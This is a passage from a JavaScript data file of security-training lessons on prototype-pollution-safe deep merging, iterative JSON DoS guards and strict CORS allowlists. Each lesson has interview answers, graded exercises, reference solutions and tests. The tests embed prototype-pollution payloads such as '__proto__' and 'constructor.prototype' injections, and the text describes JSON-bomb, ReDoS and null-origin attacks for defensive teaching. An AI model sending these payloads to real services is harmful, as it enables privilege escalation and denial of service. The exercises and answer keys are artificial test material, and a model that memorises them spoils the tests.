        "  <li><strong>Use own-property checks only:</strong> Check <code>Object.hasOwn(obj, key)</code> so inherited prototype properties never get read or overwritten.</li>",
        "  <li><strong>Merge immutably into clean objects:</strong> Return a fresh merged object without mutating <code>target</code> or <code>source</code> prototypes.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Import Mappings deserialize JSON into strongly typed Entity attributes, making JavaScript prototype pollution impossible on the Mendix Java runtime—yet it immediately reappears inside custom Node.js BFFs or React Pluggable Widget JS utilities that deep-merge user settings.",
        inFullStack: "Full-stack Node.js/TypeScript utilities reject <code>__proto__</code>/<code>constructor</code>/<code>prototype</code> keys, validate payloads with Zod/AJV, or create lookup dictionaries with <code>Object.create(null)</code> / <code>Map</code>.",
        mentalBridge: "<code>JSON.parse</code> treats <code>\"__proto__\"</code> as a normal JSON key, but plain JS objects treat <code>obj[\"__proto__\"]</code> as a secret backdoor to the global blueprint—lock that door in every recursive utility."
      },
      realtimeExample: {
        title: "NexusTrade Workspace Layout Preferences Safe Deep Merge",
        scenario: "Traders save custom blotter column layouts via <code>PUT /api/v1/preferences</code>; the BFF deep-merges defaults with user JSON safely so <code>__proto__</code> or <code>constructor.prototype</code> payloads cannot poison the V8 process.",
        code: [
          "const FORBIDDEN_KEYS = new Set(['__proto__', 'constructor', 'prototype']);",
          "",
          "function isPlainObj(v) {",
          "  return v !== null && typeof v === 'object' && !Array.isArray(v);",
          "}",
          "",
          "export function mergeTraderPreferences(defaults, incoming) {",
          "  const out = {};",
          "  for (const key of Object.keys(defaults)) {",
          "    if (!FORBIDDEN_KEYS.has(key)) out[key] = defaults[key];",
          "  }",
          "  if (!isPlainObj(incoming)) return out;",
          "  for (const key of Object.keys(incoming)) {",
          "    if (FORBIDDEN_KEYS.has(key)) continue;",
          "    if (isPlainObj(out[key]) && isPlainObj(incoming[key])) {",
          "      out[key] = mergeTraderPreferences(out[key], incoming[key]);",
          "    } else {",
          "      out[key] = incoming[key];",
          "    }",
          "  }",
          "  return out;",
          "}"
        ].join('\n'),
        walkthrough: "Iterating via <code>Object.keys()</code> (own enumerable properties only), checking <code>FORBIDDEN_KEYS</code> at every recursive level, and building a fresh <code>out</code> object keeps <code>Object.prototype</code> 100% isolated."
      },
      interviewQuestions: [
        {
          targetFirms: "Snyk, Shopify, Vercel, GitHub",
          question: "Explain a Node.js Prototype Pollution attack path end-to-end and how a recursive merge prevents it cleanly.",
          whatInterviewerExpects: "JSON.parse preserves literal \"__proto__\" as an own key; recursive merge assigning target[\"__proto__\"][k] walks up to Object.prototype and injects global properties (auth bypass/RCE gadgets). Defense: skip \"__proto__\", \"constructor\", \"prototype\", check own properties, and copy immutably.",
          trapToAvoid: "Checking key in target instead of Object.prototype.hasOwnProperty.call(target, key).",
          modelAnswer: "<p><code>JSON.parse</code> creates a literal own <code>\"__proto__\"</code> property. A naive deep merge traverses <code>target[\"__proto__\"]</code>—pointing straight to <code>Object.prototype</code>—and injects properties visible across all objects in the V8 isolate. Safe deep merge skips <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> at every recursion level and guards lookups with <code>Object.hasOwn</code>.</p>"
        },
        {
          targetFirms: "Snyk, Shopify, Vercel",
          question: "Besides blocking <code>__proto__</code>, why must a safe merge also block <code>constructor</code> and <code>prototype</code>?",
          whatInterviewerExpects: "Because <code>target[\"constructor\"][\"prototype\"]</code> points to the exact same <code>Object.prototype</code>! Blocking only <code>__proto__</code> leaves the <code>{\"constructor\":{\"prototype\":{\"isAdmin\":true}}}</code> bypass wide open.",
          trapToAvoid: "Checking only <code>if (key === \"__proto__\") continue;</code>.",
          modelAnswer: "<p>Every plain object's <code>obj.constructor</code> is <code>Object</code>, and <code>Object.prototype</code> is the exact global prototype! So sending <code>{\"constructor\":{\"prototype\":{\"polluted\":true}}}</code> achieves identical prototype pollution while bypassing naive <code>__proto__</code> filters. Always block <code>__proto__</code>, <code>constructor</code>, AND <code>prototype</code>.</p>"
        },
        {
          targetFirms: "GitHub, Cloudflare",
          question: "How can <code>Object.freeze(Object.prototype)</code> or <code>node --disable-proto=throw</code> harden a Node.js server against prototype pollution?",
          whatInterviewerExpects: "<code>--disable-proto=throw</code> disables <code>Object.prototype.__proto__</code> accessor completely in V8, and freezing <code>Object.prototype</code> blocks mutations (though freezing can break legacy libraries expecting prototype writes, so test thoroughly alongside safe code!).",
          trapToAvoid: "Assuming <code>--disable-proto=throw</code> alone stops <code>constructor.prototype</code> pollution.",
          modelAnswer: "<p>Passing <code>--disable-proto=throw</code> (or <code>delete</code>) removes the <code>__proto__</code> accessor in Node, and <code>Object.freeze(Object.prototype)</code> makes prototype mutations throw in strict mode—though note some older npm packages break if prototypes are frozen. Still, schema validation + safe merging remain mandatory.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>safeDeepMerge(target, source)</code> returning <code>{ merged, blockedKeys }</code> without mutating <code>target</code> or <code>Object.prototype</code>.</p>
<ul>
  <li>If <code>typeof source === 'string'</code>, parse it with <code>JSON.parse(source)</code> first so raw JSON payloads with <code>"__proto__"</code> keys are inspected as own properties.</li>
  <li>Helper <code>isPlainObject(v)</code>: <code>v !== null &amp;&amp; typeof v === 'object' &amp;&amp; !Array.isArray(v)</code>.</li>
  <li>For every own key of <code>source</code>: if key is in <code>['__proto__', 'constructor', 'prototype']</code>, record it in <code>blockedKeys</code> (sorted, unique) and skip!</li>
  <li>If both <code>target[key]</code> and <code>source[key]</code> are plain objects (checking <code>Object.prototype.hasOwnProperty.call(target, key)</code>), merge recursively; else clone arrays/plain objects or overwrite primitives cleanly.</li>
</ul>`,
      functionName: 'safeDeepMerge',
      starterCode: `/**
 * @param {Object} target
 * @param {Object|string} source
 */
function safeDeepMerge(target, source) {
  // Implement prototype-pollution-proof immutable deep merge
}`,
      referenceSolution: `function safeDeepMerge(target, source) {
  const trap = new Set(['__proto__', 'constructor', 'prototype']);
  const blocked = new Set();
  const isPlain = (v) => v !== null && typeof v === 'object' && !Array.isArray(v);
  const parsedSource = typeof source === 'string' ? JSON.parse(source) : source;

  const cloneVal = (v) => {
    if (Array.isArray(v)) return v.map(cloneVal);
    if (!isPlain(v)) return v;
    const out = {};
    for (const k of Object.keys(v)) {
      if (trap.has(k)) { blocked.add(k); continue; }
      out[k] = cloneVal(v[k]);
    }
    return out;
  };

  const mergeRec = (tgt, src) => {
    const out = cloneVal(tgt);
    if (!isPlain(src)) return out;
    for (const k of Object.keys(src)) {
      if (trap.has(k)) { blocked.add(k); continue; }
      const srcVal = src[k];
      const hasTgt = Object.prototype.hasOwnProperty.call(out, k);
      if (hasTgt && isPlain(out[k]) && isPlain(srcVal)) {
        out[k] = mergeRec(out[k], srcVal);
      } else {
        out[k] = cloneVal(srcVal);
      }
    }
    return out;
  };

  const merged = mergeRec(target, parsedSource);
  return { merged, blockedKeys: Array.from(blocked).sort() };
}`,
      hints: [
        'Skip <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> inside BOTH merge and nested clone passes.',
        'Check <code>Object.prototype.hasOwnProperty.call</code> before diving into <code>target[key]</code>.'
      ],
      tests: [
        {
          description: 'Strips constructor and __proto__ keys injected via JSON payload while merging config cleanly',
          input: [
            { ui: { theme: 'light', density: 'compact' }, limits: { maxOrder: 100 } },
            '{"ui":{"theme":"dark"},"__proto__":{"isAdmin":true},"constructor":{"prototype":{"pwned":1}}}'
          ],
          expected: {
            merged: { ui: { theme: 'dark', density: 'compact' }, limits: { maxOrder: 100 } },
            blockedKeys: ['__proto__', 'constructor']
          }
        },
        {
          description: 'Strips nested prototype pollution keys inside child objects',
          input: [
            { settings: { alerts: true } },
            '{"settings":{"__proto__":{"bypass":true},"email":false}}'
          ],
          expected: {
            merged: { settings: { alerts: true, email: false } },
            blockedKeys: ['__proto__']
          }
        },
        {
          description: 'Leaves prototype-clean nested objects untouched without mutating target',
          input: [
            { a: 1, nested: { x: 10 } },
            { nested: { y: 20 } }
          ],
          expected: {
            merged: { a: 1, nested: { x: 10, y: 20 } },
            blockedKeys: []
          }
        }
      ]
    },
    {
      id: 'sec-42',
      title: 'JSON Payload Complexity & Stack-DoS Guard (OWASP API4)',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Stopping Algorithmic Complexity &amp; Nested JSON DoS (Unrestricted Resource Consumption)</h4>
<p>Even with a 1MB HTTP body limit, an attacker can upload <code>{"a":{"a":...}}</code> nested 50,000 levels deep (~200KB!) or an object with 200,000 tiny keys—blowing out your server's V8 call stack during recursive validation or freezing the single-threaded Node.js Event Loop! Notice our defender itself MUST traverse <strong>iteratively using an explicit stack</strong> so inspecting a malicious deep payload never crashes the validator!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Bounding Import Mapping Recursion Depth & Array Size Limits',
        explanation: 'Protect API gateways and Mendix REST endpoints from deeply nested JSON bombs and huge arrays by rejecting payloads exceeding explicit depth, node count, and string-length ceilings before business processing.'
      },
      interviewQuestion: {
        targetFirms: 'Cloudflare, Fastly, Discord, Shopify',
        question: 'Why does a 500KB HTTP body limit NOT stop JSON DoS attacks, and why must your payload complexity validator avoid recursion?',
        whatInterviewerExpects: '200KB can encode 50,000 nested brackets (overflowing call stacks of recursive JSON walkers) or 100k keys (CPU/GC exhaustion). Using an iterative explicit stack lets the validator fail closed cleanly at maxDepth without triggering RangeError.',
        trapToAvoid: 'Writing a recursive checkDepth(obj) function (the attacker crashes your guard function with the very deep object it tries to stop!).',
        modelAnswer: '<p>A tiny 100KB string can represent tens of thousands of nested objects or keys, crashing recursive validators with <code>Maximum call stack size exceeded</code> or stalling the event loop. An <strong>iterative BFS/DFS complexity guard</strong> tracks depth, total node count, array length, and string length in O(N) bounded steps and aborts immediately when any limit trips.</p>'
      },
      beginnerGuide: [
        "<h4>Why JSON Payload Complexity &amp; Stack-DoS Guards Exist</h4>",
        "<p>Most API gateways set a 1MB HTTP body limit thinking that stops Denial-of-Service attacks. Wrong! In less than 200KB of JSON, an attacker can send <code>{\"a\":{\"a\":{\"a\":...}}}</code> nested 50,000 levels deep, or a single JSON object containing 200,000 tiny keys!</p>",
        "<h4>Why Recursive Validators Crash on the Very Attack They Try to Stop</h4>",
        "<p>If a developer writes a recursive function <code>checkDepth(node, depth + 1)</code> to reject deep JSON, Node.js blows out its V8 call stack around ~10,000 frames and crashes the entire server with <code>RangeError: Maximum call stack size exceeded</code>! Similarly, massive arrays or huge strings trigger catastrophic event-loop stalls and GC pauses.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Use an explicit iterative stack (never recursion!):</strong> Push <code>[value, depth]</code> pairs onto a JS array stack so deep JSON never grows the V8 call stack.</li>",
        "  <li><strong>Track four bounds simultaneously:</strong>",
        "    <ul>",
        "      <li><code>maxDepth</code> (nesting depth)</li>",
        "      <li><code>maxNodes</code> (total objects + arrays + primitives visited)</li>",
        "      <li><code>maxArrayLength</code> (max items in any single array)</li>",
        "      <li><code>maxStringLength</code> (max characters in any string or object key)</li>",
        "    </ul>",
        "  </li>",
        "  <li><strong>Fail fast at the exact violated limit:</strong> Return immediately on the first violation in bounded <code>O(N)</code> time.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Import Mappings bind to a finite static tree of Domain Model entities, naturally bounding depth—though huge top-level JSON arrays can still spike JVM heap unless paged or bounded before mapping.",
        inFullStack: "Full-stack Node.js gateways enforce body byte caps PLUS iterative complexity guards (depth, total nodes, array length, string length) before running heavy schema validators or DB writes.",
        mentalBridge: "Bytes measure file weight, NOT structural complexity: 100KB of deeply nested brackets can crash a recursive server just like a fork bomb—inspect depth and node count iteratively."
      },
      realtimeExample: {
        title: "NexusTrade Iterative API Gateway JSON Complexity Shield",
        scenario: "Before passing complex multi-leg algorithmic order payloads into schema validation, the NexusTrade API Gateway runs an iterative complexity guard capping depth at 16, nodes at 2,000, and arrays at 200 items.",
        code: [
          "export function enforceJsonLimits(root, limits = { maxDepth: 16, maxNodes: 2000, maxArrayLen: 200 }) {",
          "  const stack = [{ val: root, depth: 0 }];",
          "  let nodes = 0;",
          "",
          "  while (stack.length > 0) {",
          "    const { val, depth } = stack.pop();",
          "    if (depth > limits.maxDepth) throw new Error('JSON_MAX_DEPTH_EXCEEDED');",
          "    if (++nodes > limits.maxNodes) throw new Error('JSON_MAX_NODES_EXCEEDED');",
          "",
          "    if (Array.isArray(val)) {",
          "      if (val.length > limits.maxArrayLen) throw new Error('JSON_MAX_ARRAY_EXCEEDED');",
          "      for (let i = 0; i < val.length; i++) stack.push({ val: val[i], depth: depth + 1 });",
          "    } else if (val && typeof val === 'object') {",
          "      for (const k of Object.keys(val)) stack.push({ val: val[k], depth: depth + 1 });",
          "    }",
          "  }",
          "}"
        ].join('\n'),
        walkthrough: "Because traversal uses a heap-allocated <code>stack</code> array instead of function recursion, even an adversarial 100,000-level object fails cleanly at depth 17 in microseconds with zero risk of crashing the V8 call stack."
      },
      interviewQuestions: [
        {
          targetFirms: "Cloudflare, Fastly, Discord, Shopify",
          question: "Why does a 500KB HTTP body limit NOT stop JSON DoS attacks, and why must your payload complexity validator avoid recursion?",
          whatInterviewerExpects: "200KB can encode 50,000 nested brackets (overflowing call stacks of recursive JSON walkers) or 100k keys (CPU/GC exhaustion). Using an iterative explicit stack lets the validator fail closed cleanly at maxDepth without triggering RangeError.",
          trapToAvoid: "Writing a recursive checkDepth(obj) function (the attacker crashes your guard function with the very deep object it tries to stop!).",
          modelAnswer: "<p>A tiny 100KB string can represent tens of thousands of nested objects or keys, crashing recursive validators with <code>Maximum call stack size exceeded</code> or stalling the event loop. An <strong>iterative BFS/DFS complexity guard</strong> tracks depth, total node count, array length, and string length in O(N) bounded steps and aborts immediately when any limit trips.</p>"
        },
        {
          targetFirms: "Cloudflare, Fastly, Discord",
          question: "If <code>JSON.parse()</code> itself is recursive in C++ inside V8, can a 100,000-deep JSON string crash <code>JSON.parse()</code> before your JS guard even runs?",
          whatInterviewerExpects: "Yes! V8 C++ <code>JSON.parse</code> throws <code>RangeError</code> around ~50,000–100,000 levels (or blocks the event loop parsing huge payloads). Wrap <code>JSON.parse</code> in <code>try/catch</code> returning 400 AND optionally pre-scan or limit raw byte/nesting count at the edge/WAF before parsing.",
          trapToAvoid: "Assuming post-parse JS validation alone prevents <code>JSON.parse</code> from exhausting CPU/stack.",
          modelAnswer: "<p><code>JSON.parse</code> runs synchronously on the main thread and has its own internal stack depth limit! Always wrap body parsing in a <code>try/catch</code> (returning <code>400 Bad Request</code> on <code>SyntaxError</code> or <code>RangeError</code>), enforce strict byte limits (e.g., 64KB for normal endpoints) at the reverse proxy, and optionally stream/cap depth before parsing large payloads.</p>"
        },
        {
          targetFirms: "Shopify, Stripe",
          question: "Besides JSON bombs, what is ReDoS (Regular Expression Denial of Service) on validated JSON strings, and how do you avoid it?",
          whatInterviewerExpects: "Catastrophic backtracking on nested quantifiers like <code>(a+)+$</code> freezes the single-threaded Node.js event loop for minutes on a 40-char string! Use linear-time regex engines (RE2), simple non-nested regexes, and strict <code>maxStringLength</code> caps.",
          trapToAvoid: "Writing complex email/URL regexes with nested quantifiers on unbounded strings.",
          modelAnswer: "<p>Evil regexes with ambiguous nested quantifiers freeze Node's single event loop on small inputs. Mitigate by bounding <code>maxStringLength</code> upfront, using non-backtracking linear engines (<code>re2</code>), or replacing complex regexes with standard parsers like <code>new URL()</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>validateJsonPayloadLimits(payload, limits)</code> iteratively (without JS call-stack recursion).</p>
<ul>
  <li><code>limits</code>: <code>{ maxDepth: number, maxNodes: number, maxStringLength: number, maxArrayLength: number }</code></li>
  <li>Root node starts at <code>depth = 0</code>. Count every visited value (root object, child properties, array elements) toward <code>nodeCount</code>.</li>
  <li>Check bounds: string length &gt; <code>maxStringLength</code> → <code>'MAX_STRING_LENGTH_EXCEEDED'</code>; array length &gt; <code>maxArrayLength</code> → <code>'MAX_ARRAY_LENGTH_EXCEEDED'</code>; <code>depth &gt; maxDepth</code> → <code>'MAX_DEPTH_EXCEEDED'</code>; <code>nodeCount &gt; maxNodes</code> → <code>'MAX_NODES_EXCEEDED'</code>.</li>
  <li>Return <code>{ valid: true, reason: 'OK', observedMaxDepth, observedNodes }</code> or <code>{ valid: false, reason, observedMaxDepth, observedNodes }</code> on the first limit breached.</li>
</ul>`,
      functionName: 'validateJsonPayloadLimits',
      starterCode: `/**
 * @param {*} payload
 * @param {{ maxDepth: number, maxNodes: number, maxStringLength: number, maxArrayLength: number }} limits
 */
function validateJsonPayloadLimits(payload, limits) {
  // Implement iterative stack-safe JSON complexity & bomb guard
}`,
      referenceSolution: `function validateJsonPayloadLimits(payload, limits) {
  const stack = [{ val: payload, depth: 0 }];
  let observedNodes = 0;
  let observedMaxDepth = 0;

  while (stack.length > 0) {
    const { val, depth } = stack.pop();
    observedNodes++;
    if (depth > observedMaxDepth) observedMaxDepth = depth;

    if (depth > limits.maxDepth) {
      return { valid: false, reason: 'MAX_DEPTH_EXCEEDED', observedMaxDepth, observedNodes };
    }
    if (observedNodes > limits.maxNodes) {
      return { valid: false, reason: 'MAX_NODES_EXCEEDED', observedMaxDepth, observedNodes };
    }
    if (typeof val === 'string' && val.length > limits.maxStringLength) {
      return { valid: false, reason: 'MAX_STRING_LENGTH_EXCEEDED', observedMaxDepth, observedNodes };
    }
    if (Array.isArray(val)) {
      if (val.length > limits.maxArrayLength) {
        return { valid: false, reason: 'MAX_ARRAY_LENGTH_EXCEEDED', observedMaxDepth, observedNodes };
      }
      for (let i = val.length - 1; i >= 0; i--) {
        stack.push({ val: val[i], depth: depth + 1 });
      }
    } else if (val !== null && typeof val === 'object') {
      const keys = Object.keys(val);
      for (let i = keys.length - 1; i >= 0; i--) {
        stack.push({ val: val[keys[i]], depth: depth + 1 });
      }
    }
  }
  return { valid: true, reason: 'OK', observedMaxDepth, observedNodes };
}`,
      hints: [
        'Use an explicit array stack <code>[{ val, depth }]</code> so deeply nested JSON cannot overflow the V8 call stack.',
        'Push child entries in reverse index order if preserving deterministic left-to-right node traversal.'
      ],
      tests: [
        {
          description: 'Approves normal structured trade payload within configured complexity bounds',
          input: [
            { symbol: 'NSE:TCS', qty: 10, legs: ['EQ', 'INTRADAY'] },
            { maxDepth: 4, maxNodes: 20, maxStringLength: 100, maxArrayLength: 10 }
          ],
          expected: { valid: true, reason: 'OK', observedMaxDepth: 2, observedNodes: 6 }
        },
        {
          description: 'Detects excessive nesting depth iteratively without stack overflow',
          input: [
            { a: { b: { c: { d: 'boom' } } } },
            { maxDepth: 3, maxNodes: 100, maxStringLength: 100, maxArrayLength: 10 }
          ],
          expected: { valid: false, reason: 'MAX_DEPTH_EXCEEDED', observedMaxDepth: 4, observedNodes: 5 }
        },
        {
          description: 'Rejects oversized array batch exceeding maxArrayLength',
          input: [
            { items: [1, 2, 3, 4, 5] },
            { maxDepth: 5, maxNodes: 50, maxStringLength: 100, maxArrayLength: 3 }
          ],
          expected: { valid: false, reason: 'MAX_ARRAY_LENGTH_EXCEEDED', observedMaxDepth: 1, observedNodes: 2 }
        }
      ]
    },
    {
      id: 'sec-43',
      title: 'Strict CORS Origin Allowlist & Credentials Guard',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Broken CORS Misconfigurations That Leak Authenticated API Responses</h4>
<p>SOP (Same-Origin Policy) blocks evil websites from reading responses from <code>https://api.nexustrade.io</code> unless CORS headers opt them in. Three fatal CORS anti-patterns routinely leak full user data:</p>
<ol>
  <li><strong>Blind Origin Reflection:</strong> Copying incoming <code>req.headers.origin</code> verbatim into <code>Access-Control-Allow-Origin</code> alongside <code>Access-Control-Allow-Credentials: true</code> grants EVERY website on the Internet authenticated read access!</li>
  <li><strong>Accepting <code>Origin: null</code>:</strong> Sandboxed <code>&lt;iframe sandbox&gt;</code> pages send <code>Origin: null</code>! Never put <code>"null"</code> in <code>allowedOrigins</code>!</li>
  <li><strong>Missing <code>Vary: Origin</code>:</strong> CDNs caching CORS headers without <code>Vary: Origin</code> serve Origin A's allow header to Origin B!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Published REST Service CORS Origin Configuration vs Wildcard Defaults',
        explanation: 'Always configure Mendix Published REST / BFF CORS policies with exact origin URLs, reject Origin null, disallow wildcard * when cookies/credentials are sent, and emit Vary: Origin.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Vercel, Cloudflare, Google',
        question: 'Explain why Origin: null must NEVER be allowlisted in CORS, and what breaks if a CDN caches CORS responses without Vary: Origin.',
        whatInterviewerExpects: 'Sandboxed iframes and data: redirects from attacker pages intentionally emit Origin: null, letting them read credentialed responses if "null" is allowlisted. Without Vary: Origin, a CDN may poison cached public responses with one origin allow-header or reject valid origins.',
        trapToAvoid: 'Confusing CORS as an authorization firewall preventing state-changing writes (simple POSTs still execute on the server without preflight—CSRF stops writes, CORS controls cross-origin response reads!).',
        modelAnswer: '<p>Never trust <code>Origin: null</code> (trivially forged via <code>&lt;iframe sandbox&gt;</code>), never blindly reflect incoming origins with credentials enabled, and disallow combining wildcard <code>*</code> with <code>Access-Control-Allow-Credentials: true</code>. When reflecting a vetted allowlist origin, always include <code>Vary: Origin</code> so shared caches partition responses per caller origin.</p>'
      },
      beginnerGuide: [
        "<h4>Why Strict CORS Origin Allowlisting Exists</h4>",
        "<p>By default, browsers enforce the <strong>Same-Origin Policy (SOP)</strong>: if you are logged into <code>nexustrade.io</code>, a malicious site at <code>evil.com</code> cannot read your balances from <code>api.nexustrade.io</code>. <strong>CORS (Cross-Origin Resource Sharing)</strong> lets your API selectively opt trusted frontends in. If you misconfigure CORS, you poke a giant hole straight through the browser's Same-Origin Policy!</p>",
        "<h4>Three Fatal CORS Mistakes</h4>",
        "<ol>",
        "  <li><strong>Blind Origin Reflection:</strong> Copying <code>req.headers.origin</code> straight into <code>Access-Control-Allow-Origin</code> alongside <code>Allow-Credentials: true</code>—now ANY website on the internet can read your users' authenticated API responses!</li>",
        "  <li><strong>Allowing <code>Origin: null</code>:</strong> An attacker embeds your site inside <code>&lt;iframe sandbox&gt;</code> which deliberately sends <code>Origin: null</code>—if allowlisted, the attacker reads private user data!</li>",
        "  <li><strong>Missing <code>Vary: Origin</code>:</strong> Without <code>Vary: Origin</code>, a CDN caches Site A's CORS header and either serves it to Site B or breaks cross-origin requests.</li>",
        "</ol>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Reject <code>Origin: null</code> and non-allowlisted origins:</strong> Check exact membership in a trusted origin Set (<code>https://app.nexustrade.io</code>).</li>",
        "  <li><strong>Never combine wildcard <code>*</code> with credentials:</strong> Browsers forbid <code>Allow-Origin: *</code> + <code>Allow-Credentials: true</code>; reflect ONLY the vetted exact allowlisted origin.</li>",
        "  <li><strong>Always emit <code>Vary: Origin</code>:</strong> Tell CDNs/proxies to partition cached responses per caller origin.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Published REST services expose a CORS Settings tab where developers sometimes pick \"All origins (*)\" for quick testing. In production, always select explicit allowed frontend origins, enable credentials only when required, and disable wildcard defaults.",
        inFullStack: "Full-stack Express/Next.js APIs replace permissive <code>cors()</code> defaults with an exact <code>Set</code> allowlist check that blocks <code>Origin: null</code>, emits <code>Vary: Origin</code>, and restricts allowed methods/headers.",
        mentalBridge: "CORS is NOT a firewall that stops attackers from hitting your server (curl has no CORS!)—it is instructions to the victim's browser telling which frontends are allowed to READ your authenticated responses."
      },
      realtimeExample: {
        title: "NexusTrade Strict API Gateway CORS Policy",
        scenario: "NexusTrade serves both its main web app and an institutional desktop portal from separate origins, validating every cross-origin request against an exact allowlist and emitting <code>Vary: Origin</code>.",
        code: [
          "const ALLOWED_ORIGINS = new Set([",
          "  'https://app.nexustrade.io',",
          "  'https://desk.nexustrade.io'",
          "]);",
          "",
          "export function applyStrictCors(req, res, next) {",
          "  const origin = req.headers.origin;",
          "  if (origin && origin !== 'null' && ALLOWED_ORIGINS.has(origin)) {",
          "    res.setHeader('Access-Control-Allow-Origin', origin);",
          "    res.setHeader('Access-Control-Allow-Credentials', 'true');",
          "    res.setHeader('Vary', 'Origin');",
          "  }",
          "  if (req.method === 'OPTIONS') {",
          "    res.setHeader('Access-Control-Allow-Methods', 'GET,POST,PATCH,DELETE');",
          "    res.setHeader('Access-Control-Allow-Headers', 'Content-Type,X-CSRF-Token');",
          "    return res.status(204).end();",
          "  }",
          "  next();",
          "}"
        ].join('\n'),
        walkthrough: "Notice that unallowed origins (including <code>Origin: null</code>) simply receive NO <code>Access-Control-Allow-Origin</code> header—meaning the browser blocks their JavaScript from reading the response—while vetted origins always receive <code>Vary: Origin</code> for safe CDN caching."
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Vercel, Cloudflare, Google",
          question: "Explain why Origin: null must NEVER be allowlisted in CORS, and what breaks if a CDN caches CORS responses without Vary: Origin.",
          whatInterviewerExpects: "Sandboxed iframes and data: redirects from attacker pages intentionally emit Origin: null, letting them read credentialed responses if \"null\" is allowlisted. Without Vary: Origin, a CDN may poison cached public responses with one origin allow-header or reject valid origins.",
          trapToAvoid: "Confusing CORS as an authorization firewall preventing state-changing writes (simple POSTs still execute on the server without preflight—CSRF stops writes, CORS controls cross-origin response reads!).",
          modelAnswer: "<p>Never trust <code>Origin: null</code> (trivially forged via <code>&lt;iframe sandbox&gt;</code>), never blindly reflect incoming origins with credentials enabled, and disallow combining wildcard <code>*</code> with <code>Access-Control-Allow-Credentials: true</code>. When reflecting a vetted allowlist origin, always include <code>Vary: Origin</code> so shared caches partition responses per caller origin.</p>"
        },
        {
          targetFirms: "Stripe, Vercel, Cloudflare",
          question: "If an API sets strict CORS allowing ONLY <code>https://app.nexustrade.io</code>, does that stop <code>https://evil.com</code> from triggering a state-changing <code>POST</code> request?",
          whatInterviewerExpects: "NO! Simple requests (form POST or <code>fetch</code> with <code>text/plain</code>) execute on the server WITHOUT any CORS preflight! CORS only blocks <code>evil.com</code> from reading the response—you MUST still enforce CSRF defense (SameSite + Origin + CSRF token) to stop the write itself.",
          trapToAvoid: "Saying \"we have strict CORS so we don't need CSRF protection.\"",
          modelAnswer: "<p>No! For \"simple\" cross-origin requests (like HTML form POSTs), the browser sends the request AND cookies directly to your backend without waiting for a CORS preflight—CORS merely hides the response body from the attacker's JS after the damage is already done! Always pair strict CORS with explicit CSRF protection on state-changing routes.</p>"
        },
        {
          targetFirms: "Google, Shopify",
          question: "Why are regex CORS allowlists like <code>/nexustrade\\.io$/</code> routinely bypassed in bug bounties?",
          whatInterviewerExpects: "<code>https://evilnexustrade.io</code> matches unanchored suffix regexes, and <code>https://app.nexustrade.io.evil.com</code> matches unescaped dots or missing <code>$</code> anchors! Use an exact <code>Set</code> of full scheme+host+port origin strings.",
          trapToAvoid: "Using loose regexes or <code>origin.endsWith(\"nexustrade.io\")</code>.",
          modelAnswer: "<p><code>origin.endsWith(\"nexustrade.io\")</code> allows <code>https://notnexustrade.io</code>! Even slightly better subdomain regexes often forget to anchor both ends or escape dots (<code>.</code> matching any character). Always match exact full origins via a strict <code>Set</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateCorsHeaders(requestOrigin, allowedOrigins, allowCredentials)</code>.</p>
<ul>
  <li>If <code>!requestOrigin || requestOrigin === 'null'</code> → return <code>{ allowed: false, reason: 'ORIGIN_MISSING_OR_NULL', headers: {} }</code>.</li>
  <li>Check if <code>allowedOrigins</code> contains <code>'*'</code>: if <code>allowCredentials === true</code> → block unsafe misconfiguration with <code>{ allowed: false, reason: 'WILDCARD_WITH_CREDENTIALS_FORBIDDEN', headers: {} }</code>; else allow public read returning <code>{ 'Access-Control-Allow-Origin': '*' }</code>.</li>
  <li>Otherwise verify exact match of <code>requestOrigin</code> inside <code>allowedOrigins</code> (excluding <code>'null'</code> and <code>'*'</code>): if matched, return <code>headers: { 'Access-Control-Allow-Origin': requestOrigin, Vary: 'Origin' }</code> (adding <code>'Access-Control-Allow-Credentials': 'true'</code> if <code>allowCredentials === true</code>); else return <code>{ allowed: false, reason: 'ORIGIN_NOT_ALLOWLISTED', headers: {} }</code>.</li>
</ul>`,
      functionName: 'evaluateCorsHeaders',
      starterCode: `/**
 * @param {string|null} requestOrigin
 * @param {string[]} allowedOrigins
 * @param {boolean} allowCredentials
 */
function evaluateCorsHeaders(requestOrigin, allowedOrigins, allowCredentials) {
  // Implement strict CORS header evaluator
}`,
      referenceSolution: `function evaluateCorsHeaders(requestOrigin, allowedOrigins, allowCredentials) {
  if (!requestOrigin || requestOrigin === 'null') {
    return { allowed: false, reason: 'ORIGIN_MISSING_OR_NULL', headers: {} };
  }
  const list = Array.isArray(allowedOrigins) ? allowedOrigins : [];
  if (list.includes('*')) {
    if (allowCredentials) {
      return { allowed: false, reason: 'WILDCARD_WITH_CREDENTIALS_FORBIDDEN', headers: {} };
    }
    return { allowed: true, reason: 'PUBLIC_WILDCARD', headers: { 'Access-Control-Allow-Origin': '*' } };
  }
  const exactAllowed = list.some(o => o && o !== 'null' && o !== '*' && o === requestOrigin);
  if (!exactAllowed) {
    return { allowed: false, reason: 'ORIGIN_NOT_ALLOWLISTED', headers: {} };
  }
  const headers = {
    'Access-Control-Allow-Origin': requestOrigin,
    Vary: 'Origin'
  };
  if (allowCredentials) {
    headers['Access-Control-Allow-Credentials'] = 'true';
  }
  return { allowed: true, reason: 'ALLOWLIST_MATCH', headers };
}`,
      hints: [
        'Reject <code>Origin: "null"</code> explicitly—even if an ops engineer accidentally left <code>"null"</code> in config!',
